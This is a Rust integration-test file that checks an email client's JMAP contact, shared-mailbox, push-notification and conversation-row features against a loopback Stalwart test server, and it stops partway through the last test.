//! Explicitly run against the loopback Stalwart test server. No application profile or vault.
use super::*;
use crate::{gsearch, jmap, quick_rules};
use base64::Engine;
use std::collections::BTreeSet;

fn connect(user: &str, password_var: &str) -> Client {
    let password = std::env::var(password_var).expect("set the loopback test account's password");
    crate::live_stalwart::connect(user, &password)
}

fn fixture_snapshot(c: &Client) -> [BTreeSet<String>; 7] {
    let contacts = crate::contacts::fetch(c).expect("contacts offered").expect("read contacts");
    let ids = |list: Vec<Value>| list.iter().map(|m| m["id"].as_str().unwrap().to_owned()).collect::<BTreeSet<_>>();
    let strings = |list: Vec<Value>| list.iter().map(|v| v.as_str().unwrap().to_owned()).collect::<BTreeSet<_>>();
    [
        strings(c.query_all("Email/query", &c.account, json!({})).unwrap()),
        strings(c.query_all("EmailSubmission/query", &c.account, json!({})).unwrap()),
        ids(c.mailboxes().unwrap()),
        ids(contacts.cards),
        ids(contacts.books),
        ids(c.call(json!([["Calendar/get", {"accountId":c.account_for(crate::calendar::CAL),"ids":null}, "g"]]))
            .unwrap()[0][1]["list"].as_array().unwrap().clone()),
        strings(c.query_all("CalendarEvent/query", &c.account_for(crate::calendar::CAL), json!({})).unwrap()),
    ]
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_contact_merge_preserves_paged_group_references() {
    use crate::{contacts, contacts_x};
    struct CardCleanup<'a> { client: &'a Client, account: &'a str, ids: Vec<Value> }
    impl Drop for CardCleanup<'_> {
        fn drop(&mut self) {
            if !self.ids.is_empty() {
                let _ = self.client.call(json!([["ContactCard/set",
                    {"accountId": self.account, "destroy": self.ids}, "cleanup"]]));
            }
        }
    }
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let account = alice.account_for(contacts::CAP);
    let snapshot = |client: &Client| {
        let mut before = fixture_snapshot(client);
        let ids = client.query_all("ContactCard/query", &client.account_for(contacts::CAP), json!({})).unwrap();
        before[3] = ids.into_iter().map(|id| id.as_str().unwrap().to_owned()).collect();
        before
    };
    let before = [snapshot(&alice), snapshot(&bob)];
    {
        let book = contacts::default_book_in(&contacts::fetch(&alice).unwrap().unwrap().books).unwrap();
        let tag = contacts_x::new_uid();
        let linked_uid = contacts_x::new_uid();
        let card = |uid: &str| json!({"@type":"Card","version":"1.0","uid":uid,
            "addressBookIds":{book.as_str():true},"name":{"@type":"Name","full":format!("Merge fixture {tag}")}});
        let linked = card(&linked_uid);
        let mut duplicate = card(&contacts_x::new_uid());
        duplicate["notes"] = json!({"fixture":{"@type":"Note","note":"Carry this note forward"}});
        let mut group = card(&tag);
        group["kind"] = json!("group");
        group["members"] = json!({linked_uid:true});
        let reply = alice.call(json!([["ContactCard/set", {"accountId":account,
            "create":{"linked":linked,"duplicate":duplicate,"group":group}}, "c"]])).unwrap();
        let created = &reply[0][1]["created"];
        let cleanup = CardCleanup { client: &alice, account: &account, ids:
            ["linked","duplicate","group"].iter().filter_map(|key| created[*key]["id"].as_str().map(|id| json!(id))).collect() };
        assert_eq!(cleanup.ids.len(), 3, "fixture create: {}", reply[0][1]["notCreated"]);
        let [linked, duplicate, group] = cleanup.ids.as_slice() else { unreachable!() };
        let read_group = || alice.get_all("ContactCard/get", &account, &[group.clone()], None).unwrap().remove(0);
        let original_group = read_group();
        let duplicates = alice.get_all("ContactCard/get", &account, &[duplicate.clone(), linked.clone()], None).unwrap();

        let mut session = alice.session_snapshot();
        session["capabilities"]["urn:ietf:params:jmap:core"]["maxObjectsInGet"] = json!(1);
        alice.set_live_session(session);
        contacts_x::merge(&alice, &duplicates).unwrap();
        let survivor = alice.get_all("ContactCard/get", &account, &[linked.clone(), duplicate.clone()], None).unwrap();
        assert_eq!(survivor.len(), 1);
        assert_eq!(survivor[0]["id"], *linked);
        assert!(survivor[0]["notes"].to_string().contains("Carry this note forward"));
        assert_eq!(read_group(), original_group);
    }
    assert_eq!([snapshot(&alice), snapshot(&bob)], before, "both accounts returned to their initial fixture IDs");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_contact_structured_fields_and_split_photo() {
    use crate::{avatars, contacts, contacts_x};
    struct Cards<'a>(Vec<(&'a Client, String)>);
    impl Cards<'_> {
        fn remove(&mut self) -> Result<(), String> {
            while let Some((client, id)) = self.0.last() {
                contacts::delete_card(client, id)?;
                self.0.pop();
            }
            Ok(())
        }
    }
    impl Drop for Cards<'_> {
        fn drop(&mut self) {
            if let Err(e) = self.remove() { eprintln!("Could not remove a created contact: {e}"); }
        }
    }
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let before = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    let tag = chrono::Utc::now().timestamp_nanos_opt().unwrap();
    let email = format!("v33photo{tag}@barbican.test");
    let mut cleanup = Cards(Vec::new());
    let create = |c: &Client, color: [u8; 3]| {
        let account = c.account_for(contacts::CAP);
        let books = contacts::fetch(c).unwrap().unwrap().books;
        let book = contacts::default_book_in(&books).unwrap();
        let mut png = std::io::Cursor::new(Vec::new());
        image::DynamicImage::ImageRgb8(image::RgbImage::from_pixel(2, 2, image::Rgb(color)))
            .write_to(&mut png, image::ImageFormat::Png).unwrap();
        let photo = format!("data:image/png;base64,{}", base64::engine::general_purpose::STANDARD.encode(png.into_inner()));
        let r = c.call(json!([["ContactCard/set", {"accountId":account,"create":{"fixture":{
            "@type":"Card","version":"1.0","uid":contacts_x::new_uid(),"addressBookIds":{book:true},
            "name":{"@type":"Name","full":"Ada Lovelace","isOrdered":true,"phoneticSystem":"ipa","components":[
                {"@type":"NameComponent","kind":"given","value":"Ada"},
                {"@type":"NameComponent","kind":"surname","value":"Lovelace","phonetic":"lʌvleɪs"}]},
            "addresses":{"a":{"@type":"Address","isOrdered":true,"components":[
                {"@type":"AddressComponent","kind":"number","value":"12"},
                {"@type":"AddressComponent","kind":"name","value":"Main St"},
                {"@type":"AddressComponent","kind":"apartment","value":"4B"},
                {"@type":"AddressComponent","kind":"locality","value":"London"}]},
                "only":{"@type":"Address","full":"25 Example Road, Apt 6"}},
            "phones":{"p":{"@type":"Phone","number":"+1 555 0100","label":"Desk"}},
            "emails":{"e":{"@type":"EmailAddress","address":email}},
            "media":{"m":{"@type":"Media","kind":"photo","uri":photo,"mediaType":"image/png"}}
        }}}, "create"]])).unwrap();
        r[0][1]["created"]["fixture"]["id"].as_str().unwrap_or_else(|| panic!("create structured fixture: {}", r[0][1]["notCreated"])).to_owned()
    };
    let id = create(&alice, [250, 20, 25]);
    cleanup.0.push((&alice, id.clone()));
    let account = alice.account_for(contacts::CAP);
    let read = || alice.get_all("ContactCard/get", &account, &[json!(id)], None).unwrap().remove(0);
    let original = read();
    assert_eq!(original["name"]["components"][1]["phonetic"], "lʌvleɪs");
    assert_eq!(original["addresses"]["a"]["components"][2]["kind"], "apartment");
    let edit = |card: &Value| {
        let (mut form, mut fields) = contacts_x::editor_of(Some(card));
        form.given = "Augusta".into();
        fields.iter_mut().find(|f| f.key.as_deref() == Some("a")).unwrap().b = "Paris".into();
        let full = fields.iter_mut().find(|f| f.key.as_deref() == Some("only")).unwrap();
        assert_eq!(full.a, "25 Example Road, Apt 6");
        full.b = "Lyon".into();
        fields.iter_mut().find(|f| f.section == "phone").unwrap().a = "+1 555 0101".into();
        (form, fields)
    };
    let (form, fields) = edit(&original);
    let mut concurrent_name = original["name"]["components"].clone();
    concurrent_name[1]["phonetic"] = json!("lʌvleɪs-updated");
    contacts::patch_card(&alice, &id, json!({"phones/p/label":"Office","name/components":concurrent_name})).unwrap();
    assert_eq!(contacts_x::save_contact(&alice, Some(&original), &form, &fields, &contacts_x::PhotoEdit::Unchanged, None).unwrap_err(),
        contacts_x::CONTACT_CHANGED);
    let latest = read();
    let (form, fields) = edit(&latest);
    contacts_x::save_contact(&alice, Some(&latest), &form, &fields, &contacts_x::PhotoEdit::Unchanged, None).unwrap();
    let saved = read();
    assert_eq!(saved["name"]["components"][0]["value"], "Augusta");
    assert_eq!(saved["name"]["components"][1], concurrent_name[1]);
    let address = saved["addresses"]["a"]["components"].as_array().unwrap();
    assert_eq!(address[..3], original["addresses"]["a"]["components"].as_array().unwrap()[..3]);
    assert_eq!(address[3]["value"], "Paris");
    let (street, city, ..) = crate::vcard::address_parts(&saved["addresses"]["only"]);
    assert_eq!((street.as_str(), city.as_str()), ("25 Example Road, Apt 6", "Lyon"));
    assert_eq!(saved["phones"]["p"]["number"], "+1 555 0101");
    assert_eq!(saved["phones"]["p"]["label"], "Office");

    let loaded = contacts::fetch(&alice).unwrap().unwrap();
    contacts::install(loaded.books, loaded.cards);
    // This test server may use one primary ID for Mail and Contacts. Model a distinct Mail
    // primary locally without directing any server request at a synthetic account.
    let mail = if alice.account == account {
        println!("Loopback Mail and Contacts share an ID. Using a distinct Mail ID for the local lookup only.");
        alice.scoped("distinct-mail-fixture")
    } else { alice.scoped(&alice.account) };
    assert_ne!(mail.account, account);
    let photo = avatars::sender_contact_photo(Some(&mail), None, &email).expect("personal photo under primary Contacts");
    let pixel = |c: &Client, photo: &avatars::ContactPhoto| {
        let bytes = photo.bytes(Some(c)).expect("test photo");
        image::load_from_memory(&bytes).unwrap().to_rgb8().get_pixel(0, 0).0
    };
    assert_eq!(pixel(&alice, &photo), [250, 20, 25]);
    cleanup.remove().unwrap();
    let after = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    assert_eq!(before, after, "fixture IDs must be restored");
    let counts = after.each_ref().map(|snapshot| snapshot.each_ref().map(BTreeSet::len));
    println!("Fixture counts restored (mail, submissions, folders, cards, books, calendars, events): {counts:?}");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_shared_mailbox() {
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v32push{}", chrono::Utc::now().timestamp_millis());
    let folder = bob.create_mailbox(&tag, None).expect("create temporary mailbox as Bob");
    let message_id = std::cell::RefCell::new(None::<String>);
    let mut cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let find_notices = || notice_fixtures::list_shares(&alice).unwrap_or_default().into_iter()
        .filter(|n| n["objectId"] == folder.as_str() && n["objectAccountId"] == bob.account.as_str())
        .filter_map(|n| n["id"].as_str().map(str::to_owned)).collect::<Vec<_>>();
    cleanup.extra.push(Box::new(|| {
        if let Some(id) = message_id.borrow().as_ref() { let _ = bob.destroy(std::slice::from_ref(id)); }
        let _ = bob.delete_mailbox(&folder);
        for calls in notice_fixtures::destroy_calls("ShareNotification", &alice.account, &find_notices(), alice.max_set()) {
            let _ = alice.request(calls);
        }
    }));

    let mime = format!("From: bob@barbican.test\r\nTo: alice@barbican.test\r\nSubject: {tag}\r\n\r\nShared mailbox test.\r\n");
    let blob = bob.upload(mime.into_bytes(), "message/rfc822").expect("upload fixture without sending").0;
    let import = bob.call(json!([["Email/import", {"accountId": bob.account, "emails": {
        "probe": {"blobId": blob, "mailboxIds": {&folder: true}, "keywords": {}}
    }}, "fixture"]])).expect("import fixture");
    let id = import[0][1]["created"]["probe"]["id"].as_str().expect("fixture id");
    *message_id.borrow_mut() = Some(id.into());
    let share_path = format!("shareWith/{}", alice.account);
    let grant = |rights| {
        let result = bob.request(json!([["Mailbox/set", {"accountId": bob.account, "update": {
            &folder: {&share_path: rights}
        }}, "share"]])).expect("set sharing on the temporary mailbox");
        assert!(result[0][1]["updated"].get(&folder).is_some(), "ACL update: {:?}", result[0][1]["notUpdated"]);
    };
    grant(json!({"mayReadItems": true, "maySetSeen": true, "maySetKeywords": true}));
    crate::live_stalwart::refresh(&alice).unwrap();
    let shared = crate::shared_mail::fetch(&alice, false).expect("rediscover shares through Alice");
    assert!(shared.iter().any(|a| a.id == bob.account && a.boxes.iter().any(|b| b["id"] == folder.as_str())));
    let user = "alice@barbican.test";
    let row_folder = crate::unified::row_id(user, Some(&bob.account), &folder);
    let (page, _) = crate::mail::fetch_list(&alice, crate::mail::folder_filter(&row_folder, None), 25, &[], None, false).unwrap();
    let row = crate::unified::row_id(user, Some(&bob.account), id);
    assert_eq!(page.emails[0]["id"], row);
    let scoped = alice.scoped(&bob.account);
    let (message, _) = crate::msgload::fetch_for_open(&scoped, &row, false).unwrap();
    assert_eq!(message["subject"], tag);
    let plan = crate::mail::ApplyPlan {
        action: "star".into(), ids: vec![id.into()], shared: Some(bob.account.clone()), permanent: false, confirmed_delete: vec![], read_after: false,
        removed: false, archive_mode: String::new(), received: vec![], close_reader: false, open_next: None,
        expanded: false, move_scope: vec![], failures: vec![], not_sent: None, restore_patches: Default::default(), restore_destinations: Default::default(),
    };
    crate::mail::apply_remote(&alice, &plan).expect("star using Alice's shared permissions");
    assert_eq!(bob.email_body(id).unwrap()["keywords"]["$flagged"], true);
    assert!(matching(&alice, &tag).is_empty());
    eprintln!("PASS shared folder discovery, list, reader and star route through the grantor's account");
    grant(Value::Null);
    crate::live_stalwart::refresh(&alice).unwrap();
    let after = crate::shared_mail::fetch(&alice, false).expect("rediscover after revoke");
    assert!(!after.iter().any(|a| a.id == bob.account && a.boxes.iter().any(|b| b["id"] == folder.as_str())));
    drop(cleanup);
    assert!(matching(&bob, &tag).is_empty());
    assert!(!bob.mailboxes().unwrap().iter().any(|b| b["id"] == folder.as_str()));
    assert!(find_notices().is_empty());
    eprintln!("PASS removed the grant, fixture message, folder and its notices");
}

#[test]
#[ignore = "requires the loopback Stalwart Alice test account"]
fn live_pim_push() {
    fn alice() -> Client {
        connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD")
    }
    let c = alice();
    let tag = format!("v32push{}", chrono::Utc::now().timestamp_millis());
    let (tx, rx) = std::sync::mpsc::channel();
    let watcher = alice();
    let cancel = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let stop = cancel.clone();
    std::thread::spawn(move || {
        let result = watcher.watch(&["AddressBook", "FileNode", "Identity", "Calendar", "CalendarEvent"], &mut |event| {
            if stop.load(std::sync::atomic::Ordering::Relaxed) { return false; }
            tx.send(Ok(event)).is_ok()
        });
        if let Err(error) = result { let _ = tx.send(Err(error)); }
    });
    let mut cleanup = Cleanup { alice: &c, bob: &c, tag: &tag, extra: vec![] };
    cleanup.extra.push(Box::new(move || cancel.store(true, std::sync::atomic::Ordering::Relaxed)));
    assert_eq!(rx.recv_timeout(std::time::Duration::from_secs(10)).expect("open push").expect("push response"), jmap::PushEvent::Open);
    let book_acc = c.account_for("urn:ietf:params:jmap:contacts");
    let file_acc = c.account_for("urn:ietf:params:jmap:filenode");
    let cal_acc = c.account_for(crate::calendar::CAL);
    let id_acc = crate::identities::account(&c);
    let create = |ty: &str, acc: &str, v: Value| {
        let res = c.call(json!([[format!("{ty}/set"), {"accountId": acc, "create": {"probe": v}}, "0"]])).unwrap();
        res[0][1]["created"]["probe"]["id"].as_str()
            .unwrap_or_else(|| panic!("{ty} fixture refused: {:?}", res[0][1]["notCreated"])).to_owned()
    };
    let destroy = |ty: &'static str, acc: String, id: String| {
        let client = &c;
        Box::new(move || {
            let _ = client.call(json!([[format!("{ty}/set"), {"accountId": acc, "destroy": [id]}, "0"]]));
        })
    };
    let book = create("AddressBook", &book_acc, json!({"name": tag}));
    cleanup.extra.push(destroy("AddressBook", book_acc, book.clone()));
    let file = crate::files::create_in(&c, true, &file_acc, None, &tag, None).expect("create test Files folder");
    cleanup.extra.push(destroy("FileNode", file_acc, file.clone()));
    let identity = create("Identity", &id_acc, json!({"name": tag, "email": "alice@barbican.test"}));
    cleanup.extra.push(destroy("Identity", id_acc, identity.clone()));
    let calendar = create("Calendar", &cal_acc, json!({"name": tag, "isVisible": true, "isSubscribed": true}));
    cleanup.extra.push(destroy("Calendar", cal_acc.clone(), calendar.clone()));
    let event = create("CalendarEvent", &cal_acc, json!({"@type": "Event", "title": tag,
        "start": "2027-01-10T10:00:00", "timeZone": "Etc/UTC", "duration": "PT1H", "calendarIds": {&calendar: true}}));
    cleanup.extra.push(destroy("CalendarEvent", cal_acc, event.clone()));

    let mut types = std::collections::HashSet::new();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while !["AddressBook", "FileNode", "Identity", "Calendar", "CalendarEvent"].iter().all(|t| types.contains(*t)) {
        let ev = rx.recv_timeout(deadline.saturating_duration_since(std::time::Instant::now()))
            .unwrap_or_else(|e| panic!("Waited for PIM push types, got {types:?}: {e}")).expect("read push");
        if let jmap::PushEvent::State(state) = ev { types.extend(crate::livesync::pushed_types(&state, &c.account)); }
    }
    let refresh = crate::ui::timers::refresh_for(types.iter().map(String::as_str));
    assert!(refresh.contacts && refresh.files && refresh.identities && refresh.calendar);
    // The UI loads these same collections after receiving the coalesced signal.
    let has_book = || crate::contacts::fetch(&c).unwrap().unwrap().books.iter().any(|b| b["id"] == book);
    let has_file = || crate::files::fetch_nodes(&c).unwrap().nodes.iter().any(|n| n["name"] == tag);
    let has_identity = || crate::livesync::load_identities(&c).unwrap().0.iter().any(|i| i["id"] == identity);
    let has_calendar = || crate::calendar::fetch_all(&c).unwrap().cals.iter().any(|b| b["id"] == calendar);
    assert!(has_book() && has_file() && has_identity() && has_calendar());
    eprintln!("PASS loopback EventSource reported calendar, event, address book, file and identity changes");
    drop(cleanup);
    assert!(!has_book() && !has_file() && !has_identity() && !has_calendar());
    eprintln!("PASS removed the temporary PIM fixtures");
}

fn matching(c: &Client, tag: &str) -> Vec<Value> {
    let ids = c.query_all("Email/query", &c.account, json!({"filter": {"subject": tag}})).expect("query tagged mail");
    c.get_all("Email/get", &c.account, &ids, Some(&json!(["id", "subject", "keywords", "mailboxIds", "blobId"])))
        .expect("read tagged mail").into_iter().filter(|m| m["subject"].as_str().is_some_and(|s| s.contains(tag))).collect()
}

struct Cleanup<'a> {
    alice: &'a Client,
    bob: &'a Client,
    tag: &'a str,
    extra: Vec<Box<dyn FnOnce() + 'a>>,
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_conversation_rows() {
    use std::sync::{Arc, mpsc};
    use std::time::Duration;
    use crate::{mail, thread_rows, ui::actions, undo};

    let alice = Arc::new(connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD"));
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let started = chrono::Utc::now();
    let tag = format!("v32thread{}", started.timestamp_millis());
    // Bound the mailbox windows to this run so older fixtures cannot fill the first page.
    let after = started.to_rfc3339_opts(chrono::SecondsFormat::Millis, true);
    struct ExactCleanup<'a> { client: &'a Client, ids: Vec<String> }
    impl Drop for ExactCleanup<'_> {
        fn drop(&mut self) {
            if !self.ids.is_empty() {
                assert_eq!(self.client.destroy(&self.ids).expect("clean up test messages"), self.ids.len());
                eprintln!("Cleaned all {} fixtures by id", self.ids.len());
            }
        }
    }
    let mut cleanup = ExactCleanup { client: &alice, ids: vec![] };
    let roles = alice.role_ids().unwrap();
    let (inbox, sent, trash) = (&roles["inbox"], &roles["sent"], &roles["trash"]);
    let (archive, junk) = (&roles["archive"], &roles["junk"]);
    let mut create = |i: u32, folder: &str, reply: bool, subject: &str, own: bool, seen: bool, starred: bool| {
        let (sender, receiver) = if own { (&alice.username, &bob.username) } else { (&bob.username, &alice.username) };
        let mut keywords = serde_json::Map::new();
        if seen { keywords.insert("$seen".into(), json!(true)); }
        if starred { keywords.insert("$flagged".into(), json!(true)); }
        let mut m = json!({
            "mailboxIds": {folder: true}, "keywords": keywords,
            "from": [{"email": sender}], "to": [{"email": receiver}], "messageId": [format!("{tag}.{i}@barbican.test")],
            "subject": subject, "receivedAt": (started + chrono::Duration::seconds(i.into()))
                .to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
            "bodyStructure": {"partId": "t", "type": "text/plain"}, "bodyValues": {"t": {"value": "Local conversation fixture."}}
        });
        if reply {
            m["inReplyTo"] = json!([format!("{tag}.01@barbican.test")]);
            m["references"] = m["inReplyTo"].clone();
        } else if i == 1 {
            m["messageId"] = json!([format!("{tag}.01@barbican.test")]);
        }
        let r = alice.call(json!([["Email/set", {"accountId": alice.account, "create": {"fixture": m}}, "c"]])).unwrap();
        let id = r[0][1]["created"]["fixture"]["id"].as_str().unwrap_or_else(|| panic!("fixture create: {}", r[0][1])).to_string();
        cleanup.ids.push(id.clone());
        id
    };
    let subject = format!("{tag} reply plan");
    let root = create(1, inbox, false, &subject, false, false, false);
    let sent_id = create(2, sent, true, &format!("Re: {subject}"), true, true, false);
    let second = create(3, inbox, true, &format!("Re: {subject}"), false, true, true);
    let different = create(4, inbox, false, &format!("{tag} independent fixture"), false, true, false);
    let read = |ids: &[String]| alice.get_all("Email/get", &alice.account, &ids.iter().cloned().map(Value::from).collect::<Vec<_>>(),
        Some(&json!(["id", "mailboxIds", "keywords", "threadId"]))).unwrap();
    let tid = read(std::slice::from_ref(&root))[0]["threadId"].clone();
    let filter = json!({"inMailbox": inbox, "after": after});
    let page = alice.list_page(filter.clone(), 0, None, 50, true).unwrap();
    let row = |emails: &[Value]| -> Value {
        let found: Vec<_> = emails.iter().filter(|m| m["threadId"] == tid).collect();
        assert_eq!(found.len(), 1);
        found[0].clone()
    };
    let find = |m: &Value| thread_rows::members(m).map(|m| m["id"].as_str().unwrap().to_string()).collect::<std::collections::BTreeSet<_>>();
    assert_eq!(row(&page.emails)["id"], second);
    assert_eq!(find(&row(&page.emails)), [root.clone(), second.clone()].into_iter().collect());
    assert!(thread_rows::unread(&row(&page.emails)));
    assert_eq!(page.threads[tid.as_str().unwrap()], 3);
    let sent_page = alice.list_page(json!({"inMailbox": sent, "after": after}), 0, None, 50, true).unwrap();
    assert_eq!(find(&row(&sent_page.emails)), [sent_id.clone()].into_iter().collect());
    assert_eq!(alice.list_page(filter.clone(), 0, None, 50, false).unwrap().emails.iter().filter(|m| m["threadId"] == tid).count(), 2);
    eprintln!("PASS Inbox collapses two replies, Sent has its own row, and per-message mode shows two Inbox rows");

    let (send, events) = mpsc::channel();
    let listener = alice.clone();
    std::thread::spawn(move || {
        let _ = listener.watch(&["Email", "Thread"], &mut |event| {
            let stop = matches!(&event, jmap::PushEvent::State(v) if crate::livesync::pushed_types(v, &listener.account).contains("Email"));
            send.send(event).is_ok() && !stop
        });
    });
    assert_eq!(events.recv_timeout(Duration::from_secs(10)).unwrap(), jmap::PushEvent::Open);
    let reply = create(5, inbox, true, &format!("Re: {subject}"), false, false, false);
    loop {
        if let jmap::PushEvent::State(v) = events.recv_timeout(Duration::from_secs(20)).unwrap() {
            if crate::livesync::pushed_types(&v, &alice.account).contains("Email") { break; }
        }
    }
    let mut rows = page.emails;
    let mut total = page.total;
    let mut sizes = page.threads;
    let delta = alice.list_delta(&filter, page.query_state.as_deref().unwrap(), page.email_state.as_deref().unwrap(),
        page.thread_state.as_deref().unwrap(), true, &rows).unwrap().expect("collapsed queryChanges");
    jmap::apply_list_delta(&mut rows, &mut total, &mut sizes, &delta);
    assert_eq!(row(&rows)["id"], reply);
    assert_eq!(sizes[tid.as_str().unwrap()], 4);
    assert_eq!(total, page.total);
    eprintln!("PASS SSE Email push plus collapsed Email/queryChanges replaced the representative without adding a row");

    mail::install_mailboxes(&alice.account, &alice.account_scope(), alice.mailboxes().unwrap());
    let load = mail::start_list(filter.clone());
    let before = read(&[root.clone(), second.clone(), reply.clone(), sent_id.clone(), different.clone()]);
    for action in ["star".to_string(), format!("move:{sent}"), "delete".into()] {
        mail::list_landed_local(load.generation, jmap::ListPage { total, emails: rows.clone(), threads: sizes.clone(), ..Default::default() });
        let ids = mail::action_ids(std::slice::from_ref(&reply));
        assert_eq!(ids.iter().cloned().collect::<std::collections::BTreeSet<_>>(), [root.clone(), second.clone(), reply.clone()].into_iter().collect());
        let mut planned = actions::run_resolved_rows(&ids, &action, inbox, "", &ids, true);
        mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
        mail::settle(&planned.revert, true);
        let after = read(&before.iter().map(|m| m["id"].as_str().unwrap().to_string()).collect::<Vec<_>>());
        for m in &after {
            let prior = before.iter().find(|p| p["id"] == m["id"]).unwrap();
            if m["id"] == different || m["id"] == sent_id { assert_eq!(m, prior); }
            else if action == "star" { assert_eq!(m["keywords"]["$flagged"], true); }
            else {
                let target = if action == "delete" { trash } else { sent };
                assert_eq!(m["mailboxIds"], json!({target: true}));
            }
        }
        let u = planned.undo.expect("one Undo for the row");
        assert!(planned.plan.failures.is_empty(), "{:?}", planned.plan.failures);
        let patches: Vec<_> = u.rows.iter().map(|(_, m)| {
            let id = m["id"].as_str().unwrap();
            let patch = planned.plan.restore_patches.get(id).cloned().unwrap_or_else(|| undo::restore_patch(m, &u.action, u.read_after));
            (id.to_string(), patch)
        }).collect();
        assert_eq!(patches.len(), 3);
        assert_eq!(alice.update("Email/set", &alice.account, patches).unwrap().0, 3);
        let restored = read(&before.iter().map(|m| m["id"].as_str().unwrap().to_string()).collect::<Vec<_>>());
        assert_eq!(restored, before);
        eprintln!("PASS {action} touched only Inbox members of the conversation; Undo restored each original state");
    }

    let install = |filter: Value| {
        let page = alice.list_page(filter.clone(), 0, None, 50, true).unwrap();
        let generation = mail::start_list(filter).generation;
        mail::list_landed_local(generation, page);
    };
    for action in ["delete", "spam"] {
        install(filter.clone());
        let mut planned = actions::run_resolved(std::slice::from_ref(&reply), action, inbox, &reply, std::slice::from_ref(&reply));
        assert_eq!(planned.plan.ids, [reply.clone()]);
        mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
        let dst = if action == "spam" { junk } else { trash };
        assert_eq!(read(std::slice::from_ref(&reply))[0]["mailboxIds"], json!({dst: true}));
        assert_eq!(read(&[root.clone(), second.clone()]).iter().map(|m| &m["mailboxIds"]).collect::<Vec<_>>(), [&json!({inbox: true}); 2]);
        let u = planned.undo.unwrap();
        let patch = undo::restore_patch(&u.rows[0].1, action, u.read_after);
        assert_eq!(alice.update("Email/set", &alice.account, vec![(reply.clone(), patch)]).unwrap().0, 1);
    }
    eprintln!("PASS non-expanding reader Delete and spam writes affected only the chosen reply");

    install(filter.clone());
    assert_eq!(alice.move_to(std::slice::from_ref(&second), archive).unwrap().0, 1);
    let ids = mail::action_ids(std::slice::from_ref(&reply));
    assert!(ids.contains(&second));
    let mut planned = actions::run_resolved_rows(&ids, "delete", inbox, "", &ids, true);
    mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
    assert_eq!(planned.plan.failures.first().map(|f| &f.0), Some(&second));
    assert_eq!(planned.plan.failures.len(), 1);
    assert_eq!(read(std::slice::from_ref(&second))[0]["mailboxIds"], json!({archive: true}));
    let patches = planned.plan.restore_patches.into_iter().collect::<Vec<_>>();
    assert_eq!(patches.len(), 2);
    assert_eq!(alice.update("Email/set", &alice.account, patches).unwrap().0, 2);
    assert_eq!(read(std::slice::from_ref(&reply))[0]["mailboxIds"], json!({inbox: true}));
    assert_eq!(read(std::slice::from_ref(&second))[0]["mailboxIds"], json!({archive: true}));
    eprintln!("PASS a sibling moved by another client before sync stayed in Archive through Delete and Undo");

    assert_eq!(alice.set_keyword(std::slice::from_ref(&reply), "$flagged", true).unwrap().0, 1);
    install(json!({"hasKeyword": "$flagged", "after": after}));
    let ids = mail::action_ids(std::slice::from_ref(&reply));
    assert_eq!(ids.iter().cloned().collect::<std::collections::BTreeSet<_>>(), [reply.clone(), second.clone()].into_iter().collect());
    let mut planned = actions::run_resolved_rows(&ids, "delete", "", "", &ids, true);
    mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
    assert!(planned.plan.failures.is_empty(), "{:?}", planned.plan.failures);
    assert!(read(&ids).iter().all(|m| m["mailboxIds"] == json!({trash: true})));
    assert_eq!(alice.update("Email/set", &alice.account, planned.plan.restore_patches.into_iter().collect()).unwrap().0, 2);
    assert_eq!(read(std::slice::from_ref(&reply))[0]["mailboxIds"], json!({inbox: true}));
    assert_eq!(read(std::slice::from_ref(&second))[0]["mailboxIds"], json!({archive: true}));
    eprintln!("PASS Starred Delete moves matched Inbox and Archive members and Undo restores each source");

    let trash_a = create(6, trash, true, &format!("Re: {subject}"), false, true, false);
    let trash_b = create(7, trash, true, &format!("Re: {subject}"), false, true, false);
    let stale_trash = create(8, trash, true, &format!("Re: {subject}"), false, true, false);
    install(json!({"inMailbox": trash}));
    let ids = mail::action_ids(std::slice::from_ref(&stale_trash));
    assert_eq!(ids.iter().cloned().collect::<std::collections::BTreeSet<_>>(), [trash_a.clone(), trash_b.clone(), stale_trash.clone()].into_iter().collect());
    assert_eq!(alice.move_to(std::slice::from_ref(&stale_trash), archive).unwrap().0, 1);
    let mut planned = actions::run_resolved_rows(&ids, "delete", trash, "", &ids, true);
    assert!(planned.plan.permanent);
    assert!(planned.undo.is_none());
    mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
    assert_eq!(planned.plan.failures.len(), 1);
    assert_eq!(planned.plan.failures[0].0, stale_trash);
    let survivors = read(&ids);
    cleanup.ids.retain(|id| !ids.contains(id) || survivors.iter().any(|m| m["id"] == *id));
    assert_eq!(survivors.len(), 1);
    assert_eq!(survivors[0]["id"], stale_trash);
    assert_eq!(survivors[0]["mailboxIds"], json!({archive: true}));
    assert_eq!(read(&[root.clone(), second.clone(), reply.clone(), sent_id, different]).len(), 5);
    eprintln!("PASS permanent Trash Delete destroyed both Trash replies and preserved the conversation elsewhere");

    let roles = &alice.session["accounts"][&alice.account]["accountCapabilities"]["urn:ietf:params:jmap:mail"];
    eprintln!("Stalwart emailQuerySortOptions: {}", roles["emailQuerySortOptions"]);
